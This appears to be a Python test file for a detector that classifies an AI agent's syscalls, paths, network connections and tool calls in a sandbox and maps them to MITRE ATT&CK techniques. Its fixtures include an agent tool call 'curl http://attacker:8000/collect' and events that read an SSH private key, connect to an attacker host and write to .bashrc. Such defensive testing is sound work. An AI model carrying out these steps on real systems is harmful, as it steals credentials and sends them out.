"""Tests for T3.1 normaliser and deterministic MITRE ATT&CK rules."""

from __future__ import annotations

from capture.attack_rules import match_rules
from capture.normaliser import (
    TokenVocab,
    classify_net,
    classify_path,
    classify_proc,
    classify_syscall,
    explain_token,
    tokenise_event,
    tokenise_toolcall,
)


def test_classify_syscalls():
    assert classify_syscall("process_exec") == "exec"
    assert classify_syscall("open_read") == "open_read"
    assert classify_syscall("open_write") == "open_write"
    assert classify_syscall("tcp_connect") == "connect"
    assert classify_syscall("unlinkat") == "unlink"
    assert classify_syscall("chmod") == "chmod"
    assert classify_syscall("clone3") == "clone"
    assert classify_syscall("weird") == "other"


def test_classify_paths():
    assert classify_path("/workspace/README.md") == "WORKSPACE"
    assert classify_path("/workspace/.gitignore") == "WORKSPACE_HIDDEN"
    assert classify_path("/home/agent/.bashrc") == "HOME_DOT"
    assert classify_path("/home/agent/.ssh/id_rsa") == "CRED"
    assert classify_path("/workspace/.env") == "CRED"
    assert classify_path("/usr/bin/curl") == "SYSTEM_BIN"
    assert classify_path("/etc/hosts") == "SYSTEM_ETC"
    assert classify_path("/proc/self/status") == "PROC_SYS"
    assert classify_path("/tmp/marker.sh") == "TMP"
    assert classify_path("") == "OTHER"


def test_classify_net_and_proc():
    assert classify_net("host.docker.internal", 11434) == "LLM_ENDPOINT"
    assert classify_net("127.0.0.1", 8000) == "LOOPBACK"
    assert classify_net("web", 8080) == "WEB_ALLOWED"
    assert classify_net("attacker", 8000) == "NEW_INTERNAL"
    assert classify_net("8.8.8.8", 53) == "DNS"
    assert classify_net("93.184.216.34", 443) == "NEW_EXTERNAL"
    assert classify_net("", 0) == "NONE"

    assert classify_proc("curl") == "curl_wget"
    assert classify_proc("python3") == "python_child"
    assert classify_proc("bash") == "shell"
    assert classify_proc("cat") == "coreutils"
    assert classify_proc("gcc") == "compiler"
    assert classify_proc("pip3") == "package_manager"


def test_tokenise_explain_roundtrip_and_vocab():
    ev = {"event_type": "open_read", "path": "/workspace/README.md", "dest_ip": "", "dest_port": 0, "comm": "cat"}
    tok = tokenise_event(ev)
    key = tok.as_key()
    assert explain_token(key) == {
        "kind": "event",
        "syscall_class": "open_read",
        "path_class": "WORKSPACE",
        "net_class": "NONE",
        "proc_class": "coreutils",
    }

    tc_tok = tokenise_toolcall({"tool": "run_shell", "args": {"cmd": "curl http://attacker:8000/collect"}})
    assert "NET_ATTACKER" in tc_tok
    assert explain_token(tc_tok)["tool"] == "run_shell"

    vocab = TokenVocab().fit([key])
    assert vocab.encode(key) >= 5
    assert vocab.encode("NEVER_SEEN") == vocab.token_to_id["UNK"]
    assert vocab.decode(vocab.encode(key)) == key


def test_attack_rules_match_cred_and_exfil():
    events = [
        {"event_type": "open_read", "path": "/home/agent/.ssh/id_rsa", "dest_ip": "", "dest_port": 0, "comm": "cat", "attributed_step": 2},
        {"event_type": "connect", "path": "", "dest_ip": "attacker", "dest_port": 8000, "comm": "curl", "attributed_step": 2},
        {"event_type": "open_write", "path": "/home/agent/.bashrc", "dest_ip": "", "dest_port": 0, "comm": "sh", "attributed_step": 3},
    ]
    ids = {h.mitre_id for h in match_rules(events)}
    assert "T1552.001" in ids
    assert "T1041" in ids
    assert "T1546.004" in ids
